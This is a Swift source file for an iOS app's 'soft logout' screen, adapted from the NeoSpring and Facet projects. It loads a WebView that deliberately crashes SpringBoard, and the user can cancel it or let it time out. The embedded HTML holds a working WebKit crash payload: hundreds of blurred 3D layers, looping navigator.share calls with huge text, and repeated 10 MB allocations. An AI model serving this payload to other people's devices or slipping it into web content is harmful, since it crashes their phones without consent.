//
//  NeoSpringView.swift
//  玻璃大王 —— 软注销刷新 SpringBoard 视图
//
//  软注销机制改编自 GPL-3.0 开源项目 NeoSpring（https://github.com/rooootdev/neospring）
//  与 huami1314/Facet（GPL-3.0-only）；原 WebKit 技术作者 neonmodder123，
//  Swift 实现 skadz108，超时与安全取消机制参考 GestaltX / Facet。
//

import SwiftUI
import WebKit
import QuartzCore

struct NeoSpringView: View {
    @Environment(\.dismiss) private var dismiss
    @State private var running = false
    @State private var timedOut = false
    @State private var hasStarted = false

    var body: some View {
        ZStack {
            Color.black.ignoresSafeArea()

            #if !targetEnvironment(simulator)
            if running {
                NeoSpringWebView(
                    started: { hasStarted = true },
                    failed: {
                        running = false
                        timedOut = true
                    }
                )
                .frame(maxWidth: .infinity, maxHeight: .infinity)
                .allowsHitTesting(false)
                .accessibilityHidden(true)
            }
            #endif

            VStack(spacing: 18) {
                if !timedOut {
                    ProgressView()
                        .tint(.white)
                        .controlSize(.large)
                } else {
                    Image(systemName: "exclamationmark.triangle.fill")
                        .font(.largeTitle)
                        .foregroundStyle(.orange)
                }

                Text(timedOut ? "软注销未能完成" : "正在注销刷新桌面…")
                    .font(.headline)

                Text(timedOut
                     ? "当前系统版本可能不支持软注销。请点击下方关闭后，手动强制重启设备（依次按音量+、音量-，再长按电源键至出现苹果标志）。"
                     : "设备屏幕将短暂黑屏并回到锁屏界面，请稍候数秒，不会影响任何个人数据。")
                    .font(.subheadline)
                    .multilineTextAlignment(.center)
                    .foregroundStyle(.white.opacity(0.68))

                Button(timedOut ? "关闭" : "取消") {
                    GKHaptic.light()
                    running = false
                    dismiss()
                }
                .buttonStyle(.bordered)
                .tint(.white)
                .padding(.top, 8)
            }
            .foregroundStyle(.white)
            .padding(32)
            .frame(maxWidth: 440)
        }
        .task(id: hasStarted) {
            #if targetEnvironment(simulator)
            timedOut = true
            #else
            do {
                running = true
                try await Task.sleep(for: .seconds(hasStarted ? 20 : 10))
                running = false
                timedOut = true
            } catch {
                // WebView 就绪后会自动重设超时计时
            }
            #endif
        }
        .onAppear {
            DiagnosticsCenter.recordLifecycle("触发软注销（NeoSpring）")
        }
        .onChange(of: timedOut) { _, didTimeout in
            if didTimeout {
                DiagnosticsCenter.recordLifecycle("软注销超时，当前系统可能不支持")
            }
        }
        .onDisappear {
            running = false
        }
    }
}

private struct NeoSpringWebView: UIViewRepresentable {
    let started: () -> Void
    let failed: () -> Void

    func makeCoordinator() -> Coordinator {
        Coordinator(started: started, failed: failed)
    }

    func makeUIView(context: Context) -> WKWebView {
        let configuration = WKWebViewConfiguration()
        configuration.defaultWebpagePreferences.allowsContentJavaScript = true
        configuration.websiteDataStore = .nonPersistent()
        let view = VisibleWebView(frame: .zero, configuration: configuration)
        view.isOpaque = false
        view.backgroundColor = .black
        view.scrollView.backgroundColor = .black
        view.scrollView.isScrollEnabled = false
        view.navigationDelegate = context.coordinator
        view.becameVisible = { [weak view, weak coordinator = context.coordinator] in
            if let view { coordinator?.startIfReady(view) }
        }
        view.loadHTMLString(Self.document, baseURL: nil)
        return view
    }

    func updateUIView(_ view: WKWebView, context: Context) {
        context.coordinator.startIfReady(view)
    }

    static func dismantleUIView(_ view: WKWebView, coordinator: Coordinator) {
        coordinator.stopped = true
        view.navigationDelegate = nil
        (view as? VisibleWebView)?.becameVisible = nil
        view.stopLoading()
        view.evaluateJavaScript("window.stopNeoSpring && window.stopNeoSpring()", completionHandler: nil)
        view.loadHTMLString("", baseURL: nil)
    }

    private final class VisibleWebView: WKWebView {
        var becameVisible: (() -> Void)?
        override func didMoveToWindow() {
            super.didMoveToWindow()
            becameVisible?()
        }
        override func layoutSubviews() {
            super.layoutSubviews()
            becameVisible?()
        }
    }

    final class Coordinator: NSObject, WKNavigationDelegate {
        private let started: () -> Void
        private let failed: () -> Void
        private var loaded = false
        private var requested = false
        var stopped = false

        init(started: @escaping () -> Void, failed: @escaping () -> Void) {
            self.started = started
            self.failed = failed
        }

        func webView(_ webView: WKWebView, didFinish navigation: WKNavigation!) {
            guard !stopped else { return }
            loaded = true
            startIfReady(webView)
        }

        func startIfReady(_ webView: WKWebView) {
            guard loaded, !requested, !stopped, webView.window != nil else { return }
            requested = true
            DispatchQueue.main.async { [weak self, weak webView] in
                guard let self, let webView, !self.stopped, webView.window != nil else { return }
                webView.setNeedsLayout()
                webView.layoutIfNeeded()
                CATransaction.flush()
                webView.evaluateJavaScript("window.startNeoSpring()") { [weak self] _, error in
                    guard let self, !self.stopped else { return }
                    if error == nil { self.started() } else { self.failed() }
                }
            }
        }

        func webView(_ webView: WKWebView, didFail navigation: WKNavigation!, withError error: Error) {
            if !stopped { failed() }
        }

        func webView(_ webView: WKWebView, didFailProvisionalNavigation navigation: WKNavigation!, withError error: Error) {
            if !stopped { failed() }
        }

        func webViewWebContentProcessDidTerminate(_ webView: WKWebView) {
            if !stopped { failed() }
        }
    }

    private static let document = #"""
    <!DOCTYPE html>
    <html>
      <head><meta name="viewport" content="width=device-width,initial-scale=1"><style>html,body{margin:0;width:100%;height:100%;overflow:hidden;background:#000}iframe{position:fixed;inset:0;width:100%;height:100%;border:0}</style></head>
      <body>
        <iframe id="frame" srcdoc="" sandbox="allow-forms allow-modals allow-orientation-lock allow-pointer-lock allow-popups allow-presentation allow-scripts"></iframe>
        <script>
          const frame = document.getElementById('frame');
          const payload = `
            <html>
              <body>
                <script>
                  const container = document.createElement('div');
                  container.style.cssText = 'perspective: 1px; perspective-origin: 9999999% 9999999%;';
                  document.body.appendChild(container);

                  for (let i = 0; i < 500; i++) {
                    const layer = document.createElement('div');
                    layer.style.cssText = 'position: absolute; width: 100vw; height: 100vh; backdrop-filter: blur(100px); -webkit-backdrop-filter: blur(100px); transform: translate3d(100000px, 100000px, ' + i + 'px) rotateY(90deg);';
                    container.appendChild(layer);
                  }

                  setInterval(() => {
                    try {
                      if (typeof navigator.share === 'function') {
                        navigator.share({ title: 'R', text: 'R'.repeat(100000) }).catch(() => {});
                      }
                    } catch (_) {}
                    const bytes = new Uint8Array(1024 * 1024 * 10);
                    crypto.getRandomValues(bytes.subarray(0, 65536));
                  }, 0);
                <\/script>
              </body>
            </html>
          `;
          let started = false;
          let generation = 0;
          window.startNeoSpring = () => {
            if (started) return false;
            started = true;
            const run = ++generation;
            requestAnimationFrame(() => requestAnimationFrame(() => {
              if (started && generation === run) frame.srcdoc = payload;
            }));
            return true;
          };
          window.stopNeoSpring = () => {
            started = false;
            generation++;
            frame.srcdoc = '';
          };
        </script>
      </body>
    </html>
    """#
}
